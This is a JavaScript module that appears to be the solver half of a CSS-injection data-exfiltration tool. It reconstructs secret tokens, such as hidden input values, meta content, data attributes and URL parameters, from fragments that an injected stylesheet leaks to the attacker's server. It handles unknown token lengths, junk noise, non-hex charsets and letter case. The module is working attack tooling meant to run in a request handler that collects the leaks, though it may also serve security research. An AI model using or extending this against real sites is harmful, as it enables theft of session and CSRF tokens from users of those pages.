'use strict';

// Token reconstruction from leaked substrings.
//
// The CSS payload leaks:
//   - start:  the first few chars of the token
//   - end:    the last few chars of the token
//   - chunks: the *set* of every hex `windowSize`-char substring present
//             anywhere in the attribute value: the token's own windows plus
//             any hex noise from the rest of the value (e.g. "bac" from
//             "callback", or junk query parameters).
//
// Positions and repeat counts are not leaked, so we search for every token of
// the configured length that matches the start and end and only contains
// leaked windows, building it one char at a time. Candidates are ranked by how
// cheaply the leaked windows they *don't* use can be explained as junk: a
// single contiguous run of leftovers is cheap, while a token that skips part
// of the real token to detour through junk leaves extra fragments behind. If
// several tokens remain equally plausible, all of them are returned, because
// the leaked data genuinely can't tell them apart.

const { isLetter, maskedWindows } = require('../public/payload');

const HEX = '0123456789abcdef';
const escapeClass = alphabet => alphabet.replace(/[\]\\^-]/g, '\\$&');
const windowTest = (alphabet, k) => new RegExp(`^[${escapeClass(alphabet)}]{${k}}$`);

// Walks may cover up to this many fewer windows than the best walk and still
// be ranked: junk can only beat the real token on coverage by using the slack
// from the token's own repeated windows, which is small.
const COVERAGE_MARGIN = 2;
// Search limits. The solver runs inside a request handler, so it must not
// block the server: these keep the worst case (3-char windows, 40 chars, heavy
// junk) to ~0.1s, and measured accuracy at 40 chars is unchanged versus limits
// 10-40x higher.
const DEFAULT_MAX_RANKED = 500;

// Blind mode tries many lengths and ends against the same windows. Build
// their graph once, and reuse the distance map for each distinct end.
function windowGraph(chunks, alphabet, k, masked = new Set()) {
  const isWindow = windowTest(alphabet, k);
  const leaked = new Set([...(chunks || []), ...masked].filter(c => isWindow.test(c)));
  const succ = new Map();
  const into = new Map();
  for (const w of leaked) {
    const from = w.slice(0, -1);
    const to = w.slice(1);
    if (!succ.has(from)) succ.set(from, []);
    succ.get(from).push(w.slice(-1));
    if (!into.has(to)) into.set(to, []);
    into.get(to).push(from);
  }
  // Preserve alphabet order, including for bounded searches, but try windows
  // that did leak before masked ones: a masked "4444" follows itself, and would
  // fill the search with ever longer runs before the real token is reached.
  for (const [from, list] of succ) {
    const rank = c => (masked.has(from + c) ? alphabet.length : 0) + alphabet.indexOf(c);
    list.sort((a, b) => rank(a) - rank(b));
  }
  return { leaked, succ, into, finishes: new Map() };
}

function finishDistances(graph, end, k) {
  if (graph.finishes.has(end)) return graph.finishes.get(end);
  const finish = new Map();
  for (const to of graph.into.keys()) {
    if (end.length >= k - 1 ? to === end.slice(-(k - 1)) : to.endsWith(end)) finish.set(to, 0);
  }
  const queue = [...finish.keys()];
  for (let i = 0; i < queue.length; i++) {
    const to = queue[i];
    for (const from of graph.into.get(to) || []) {
      if (!finish.has(from)) {
        finish.set(from, finish.get(to) + 1);
        queue.push(from);
      }
    }
  }
  graph.finishes.set(end, finish);
  return finish;
}

// `graph` (optional) is a windowGraph() to reuse across calls. When given it
// replaces data.chunks, so it must be built from the same chunks, alphabet and
// window size as `opts`.
function tryStitch(data, opts = {}, graph) {
  const {
    windowSize: k = 4,
    tokenLength: length,
    // The chars a window can contain: hex, or a non-hex charset's lowercased
    // alphabet (see CHARSETS in public/payload.js).
    alphabet = HEX,
    context = new Set(),
    // Windows that may be in the value although they didn't leak (see
    // maskedWindows in public/payload.js).
    masked = new Set(),
    maxCandidates = 64,
    maxSteps = 200_000,
    maxRanked = DEFAULT_MAX_RANKED,
    stats,
    // Blind URL params: the leaked first chars of every hex run that follows
    // an "=" and the last chars of every run that ends the URL or meets "&"
    // or "#". Real junk is whole params, so leftovers that start or end
    // mid-run mean the candidate spliced into junk, and cost extra.
    boundaries,
  } = opts;
  const { start, end } = data || {};
  if (!start || !end || !length || length < Math.max(k, start.length, end.length)) return null;

  graph ||= windowGraph(data.chunks, alphabet, k, masked);
  // The windows a candidate may use: the leaked ones and any masked ones.
  const { leaked, succ } = graph;
  // Windows from the known text around the token are expected leftovers, and
  // masked ones may not be there at all.
  const weight = w => (context.has(w) || masked.has(w) ? 0 : 1);

  // --- search ---------------------------------------------------------------

  // Fewest further chars needed from each (k - 1)-char state to finish on the
  // known end, so walks that can no longer get there in time are cut early.
  const node = s => s.slice(-(k - 1));
  const finish = finishDistances(graph, end, k);

  const used = new Map();
  let token = '';
  let score = 0;
  let best = -1;
  let found = [];
  let steps = 0;
  let truncated = false;

  function push(c) {
    const next = token + c;
    if (next.length >= k) {
      const w = next.slice(-k);
      if (!leaked.has(w)) return false;
      const n = used.get(w) || 0;
      used.set(w, n + 1);
      if (n === 0) score += weight(w);
    }
    token = next;
    return true;
  }

  function pop() {
    if (token.length >= k) {
      const w = token.slice(-k);
      const n = used.get(w);
      if (n === 1) { used.delete(w); score -= weight(w); } else used.set(w, n - 1);
    }
    token = token.slice(0, -1);
  }

  // Stop once the step budget is spent or there are already more candidates
  // than can be ranked; this runs inside a request handler, so it must not
  // block the server for long.
  const exhausted = () => {
    if (steps > maxSteps || found.length >= maxRanked) truncated = true;
    return truncated;
  };

  function dfs() {
    steps++;
    if (exhausted()) return;
    const remaining = length - token.length;
    if (remaining === 0) {
      if (score > best) {
        best = score;
        found = found.filter(f => f.score >= best - COVERAGE_MARGIN);
      }
      found.push({ token, score });
      return;
    }
    // Each further char can cover at most one new window.
    if (score + remaining < best - COVERAGE_MARGIN) return;
    if (token.length >= k - 1 && !(finish.get(node(token)) <= remaining)) return;

    const endIndex = token.length - (length - end.length);
    let next;
    if (endIndex >= 0) next = end[endIndex];
    else if (token.length >= k - 1) next = succ.get(node(token)) || '';
    else next = alphabet;
    for (const c of next) {
      if (push(c)) { dfs(); pop(); }
      if (exhausted()) return;
    }
  }

  for (const c of start) {
    if (!push(c)) return null;
  }
  dfs();
  if (stats) stats.steps = (stats.steps || 0) + steps;
  if (!found.length) return null;

  // --- ranking --------------------------------------------------------------

  // Approximate junk chars needed to produce the windows a candidate leaves
  // unused: one char per window plus (k - 1) to start each run, where runs =
  // the minimum number of trails covering the leftover windows (per connected
  // component, the larger of 1 and the total out/in surplus). Each masked
  // window a candidate relies on costs one more.
  const unexplained = [...leaked].filter(w => weight(w) === 1);
  function leftoverCost(candidate) {
    const own = new Set();
    for (let i = 0; i + k <= candidate.length; i++) own.add(candidate.slice(i, i + k));
    const left = unexplained.filter(w => !own.has(w));
    let assumed = 0;
    if (masked.size) for (const w of own) if (masked.has(w)) assumed++;
    if (!left.length) return assumed;

    const parent = new Map();
    const find = x => {
      while (parent.get(x) !== x) x = parent.get(x);
      return x;
    };
    const balance = new Map();
    for (const w of left) {
      const a = w.slice(0, -1);
      const b = w.slice(1);
      if (!parent.has(a)) parent.set(a, a);
      if (!parent.has(b)) parent.set(b, b);
      parent.set(find(a), find(b));
      balance.set(a, (balance.get(a) || 0) + 1);
      balance.set(b, (balance.get(b) || 0) - 1);
    }
    // Group nodes by connected component once; both the run count and the
    // boundary penalty read from it.
    const comps = new Map();
    for (const [node, bal] of balance) {
      const root = find(node);
      if (!comps.has(root)) comps.set(root, []);
      comps.get(root).push([node, bal]);
    }
    let runs = 0;
    for (const nodes of comps.values()) {
      let surplus = 0;
      for (const [, bal] of nodes) surplus += Math.max(0, bal);
      runs += Math.max(1, surplus);
    }
    return assumed + left.length + runs * (k - 1) + (boundaries ? unanchored(comps) * k : 0);
  }

  // Leftover trail ends that can't be the start or end of a param value: each
  // source (more out than in) should begin a run, each sink should end one,
  // and a balanced component needs one of each somewhere.
  function unanchored(comps) {
    const { starts, ends } = boundaries;
    const a = [...starts][0]?.length || 2;
    let bad = 0;
    for (const nodes of comps.values()) {
      const sources = nodes.filter(([, b]) => b > 0);
      const sinks = nodes.filter(([, b]) => b < 0);
      if (!sources.length) {
        if (!nodes.some(([n]) => starts.has(n.slice(0, a)))) bad++;
        if (!nodes.some(([n]) => ends.has(n.slice(-a)))) bad++;
        continue;
      }
      for (const [n, b] of sources) if (!starts.has(n.slice(0, a))) bad += b;
      for (const [n, b] of sinks) if (!ends.has(n.slice(-a))) bad -= b;
    }
    return bad;
  }

  // The cost is an estimate (real junk can pass through windows the token also
  // uses), so anything within k - 1 of the best is a tie. That's still less
  // than skipping a single real window when there's no junk (1 + (k - 1)), so
  // clean extractions stay unambiguous.
  const ranked = found
    .map(f => ({ token: f.token, cost: leftoverCost(f.token) }))
    .sort((a, b) => a.cost - b.cost || (a.token < b.token ? -1 : 1));
  let kept = ranked.filter(f => f.cost <= ranked[0].cost + (k - 1));
  if (kept.length > maxCandidates) {
    kept = kept.slice(0, maxCandidates);
    truncated = true;
  }
  const tokens = kept.map(f => f.token);

  const result = { token: tokens[0], length };
  if (tokens.length > 1 || truncated) result.candidates = tokens;
  if (truncated) result.truncated = true;
  if (stats) stats.scored = kept;
  return result;
}

// --- unknown length ---------------------------------------------------------
//
// Blind mode doesn't know how long the token is, and URL params also don't
// know which of several leaked ends is the token's, so this tries every
// start/end pair over a range of lengths.
//
//   whole:  the attribute is the token (input value, meta content, data-*), so
//           every leaked window is the token's. It needs at least
//           |windows| + k - 1 chars, plus one per repeated window; every
//           length that uses every window is listed, shortest first.
//   !whole: a URL param, with junk windows from the rest of the URL. Every
//           length up to "uses every window" is tried and ranked by
//           leftover cost like tryStitch; ties across lengths are listed.

// Repeated windows make a token longer than its window count suggests; more
// than this many in one token is vanishingly rare with 3- or 4-char windows.
const REPEAT_SLACK = 6;
const DEFAULT_BUDGET = 600_000;

function stitchUnknownLength(data, opts = {}) {
  const {
    windowSize: k = 4,
    context = new Set(),
    whole = true,
    minLength = 2 * Math.max(1, ...(data.starts || []).map(s => s.length)),
    maxLength = 256,
    budget = DEFAULT_BUDGET,
    maxCandidates = 64,
    alphabet = HEX,
    stats: outStats,
  } = opts;
  const starts = [...new Set(data.starts || [])];
  const ends = [...new Set(data.ends || [])];
  const graph = windowGraph(data.chunks, alphabet, k);
  const chunks = [...graph.leaked];
  if (!starts.length || !ends.length || !chunks.length) return null;
  const boundaries = !whole && data.runStarts
    ? { starts: new Set([...data.runStarts, ...starts]), ends: new Set(ends) }
    : undefined;

  const covering = chunks.length + k - 1;
  const lo = whole ? covering : Math.max(k, minLength);
  const hi = Math.min(maxLength, covering + REPEAT_SLACK);
  let spent = 0;
  let truncated = false;
  const scored = [];

  for (let length = lo; length <= hi && !truncated; length++) {
    for (const start of starts) {
      for (const end of ends) {
        if (spent >= budget) { truncated = true; break; }
        const stats = {};
        const result = tryStitch({ start, end, chunks }, {
          windowSize: k,
          tokenLength: length,
          alphabet,
          context,
          maxSteps: Math.min(200_000, budget - spent),
          stats,
          boundaries,
        }, graph);
        spent += stats.steps || 0;
        if (result && result.truncated) truncated = true;
        if (result) for (const f of stats.scored) scored.push({ ...f, length });
      }
      if (truncated) break;
    }
  }
  if (outStats) outStats.spent = spent;
  if (!scored.length) return null;

  let pool;
  if (whole) {
    // Every length that uses every window fits, shortest first. Longer fits
    // only exist when the token repeats a substring (e.g. "fffff" leaks the
    // same windows as "ffff"), and then the count really is unknown.
    pool = scored.filter(f => f.cost === 0);
    if (!pool.length) return null; // not purely made of the charset
  } else {
    // Score by total chars explained (token + junk). Leftover cost alone
    // favours longer tokens: when a chance overlap lets the token's tail swap
    // with a junk param's, both splits fit the data equally well, and the
    // longer token would always win.
    // Loop rather than Math.min(...scored): spreading a large array as call
    // arguments throws RangeError, and heavy junk can make `scored` large.
    let best = Infinity;
    for (const f of scored) {
      f.cost += f.length;
      if (f.cost < best) best = f.cost;
    }
    pool = scored.filter(f => f.cost <= best + (k - 1));
  }
  pool.sort((a, b) => a.cost - b.cost || a.length - b.length || (a.token < b.token ? -1 : 1));
  let tokens = [...new Set(pool.map(f => f.token))];
  if (tokens.length > maxCandidates) {
    tokens = tokens.slice(0, maxCandidates);
    truncated = true;
  }

  const result = { token: tokens[0], length: tokens[0].length };
  if (tokens.length > 1 || truncated) result.candidates = tokens;
  if (truncated) result.truncated = true;
  return result;
}

// --- letter case ------------------------------------------------------------
//
// Non-hex charsets are reconstructed in lowercase (their windows are matched
// case-insensitively), and separately leak every case-sensitive 2-char window
// that contains a letter ("pairs"). Each letter's case is chosen so that every
// pair of the cased token was leaked. Candidates that leave fired pairs of
// their own (lowercased) pairs unused are ranked down: a lowercase pair leaked
// by junk elsewhere in the attribute mustn't override the uppercase pair the
// token itself fired. Pairs from the known surrounding text are expected.

// Search steps per lowercased token before giving up on it.
const MAX_CASE_STEPS = 200_000;

function assignCase(tokens, pairs, { context = new Set(), maxCandidates = 64 } = {}) {
  const fired = new Set(pairs);
  const ok = (a, b) => !(isLetter(a) || isLetter(b)) || fired.has(a + b);
  const out = [];
  let truncated = false;
  for (const folded of tokens) {
    // Cost of a casing: the relevant pairs (fired, not context, and their
    // lowercased form occurs in the token) it doesn't use. A pair can only be
    // used where its lowercased form occurs, so once the search has decided
    // the last such position without using it, it's lost for good: the count
    // of lost pairs is a lower bound on the final cost, and branches already
    // losing more than the best complete casing are cut. That finds every
    // cheapest casing without enumerating all consistent ones first.
    const lastEnd = new Map();
    for (let i = 0; i + 2 <= folded.length; i++) lastEnd.set(folded.slice(i, i + 2), i + 1);
    const settles = Array.from({ length: folded.length }, () => []);
    for (const p of fired) {
      const end = lastEnd.get(p.toLowerCase());
      if (end !== undefined && !context.has(p)) settles[end].push(p);
    }

    const used = new Map();
    const cur = [];
    let lost = 0;
    let best = Infinity;
    let found = [];
    let steps = 0;
    (function dfs(i) {
      if (++steps > MAX_CASE_STEPS) { truncated = true; return; }
      if (i === folded.length) {
        if (lost < best) { best = lost; found = []; }
        if (found.length < maxCandidates) found.push(cur.join(''));
        else truncated = true;
        return;
      }
      const c = folded[i];
      for (const o of isLetter(c) ? [c, c.toUpperCase()] : [c]) {
        if (i > 0 && !ok(cur[i - 1], o)) continue;
        const pair = i > 0 ? cur[i - 1] + o : null;
        if (pair) used.set(pair, (used.get(pair) || 0) + 1);
        cur.push(o);
        // Pairs whose last chance was the one just decided.
        const missed = settles[i].filter(p => !used.get(p)).length;
        lost += missed;
        // Keep exploring ties while there's room to record them.
        if (lost < best || (lost === best && found.length < maxCandidates)) dfs(i + 1);
        else if (lost === best) truncated = true;
        lost -= missed;
        cur.pop();
        if (pair) used.set(pair, used.get(pair) - 1);
        if (steps > MAX_CASE_STEPS) return;
      }
    })(0);
    out.push(...found);
  }
  let unique = [...new Set(out)];
  if (unique.length > maxCandidates) {
    unique = unique.slice(0, maxCandidates);
    truncated = true;
  }
  return { tokens: unique, truncated };
}

// Stitch in any charset: `charset` is a CHARSETS entry from public/payload.js.
// Hex goes straight to the window solver; non-hex charsets are solved in
// lowercase over their folded alphabet and then cased from `data.pairs`.
// `unknownLength` uses stitchUnknownLength (blind mode), else tryStitch.
// `share` is the payload's windowShare(), for targeted payloads only.
function stitchCharset(data, opts = {}) {
  const { charset, unknownLength = false, share = 1, caseContext, maxCandidates = 64, ...rest } = opts;
  const alphabet = charset ? charset.fold : HEX;
  const solve = unknownLength ? stitchUnknownLength : tryStitch;
  const masked = share > 1 ? maskedWindows(data.chunks, charset, share) : undefined;
  const result = solve(data, { ...rest, masked, maxCandidates, alphabet });
  if (!result || !charset || !charset.cased) return result;

  const folded = result.candidates || [result.token];
  const cased = assignCase(folded, data.pairs || [], { context: caseContext, maxCandidates });
  const out = {};
  let tokens = cased.tokens;
  if (!tokens.length) {
    // No casing fits (e.g. a pair request was lost): still report the token
    // in lowercase rather than nothing.
    tokens = folded;
    out.caseUnresolved = true;
  }
  const truncated = Boolean(result.truncated || cased.truncated);
  out.token = tokens[0];
  out.length = tokens[0].length;
  if (tokens.length > 1 || truncated) out.candidates = tokens;
  if (truncated) out.truncated = true;
  return out;
}

module.exports = {
  tryStitch, stitchUnknownLength, assignCase, stitchCharset, UNKNOWN_LENGTH_BUDGET: DEFAULT_BUDGET,
};
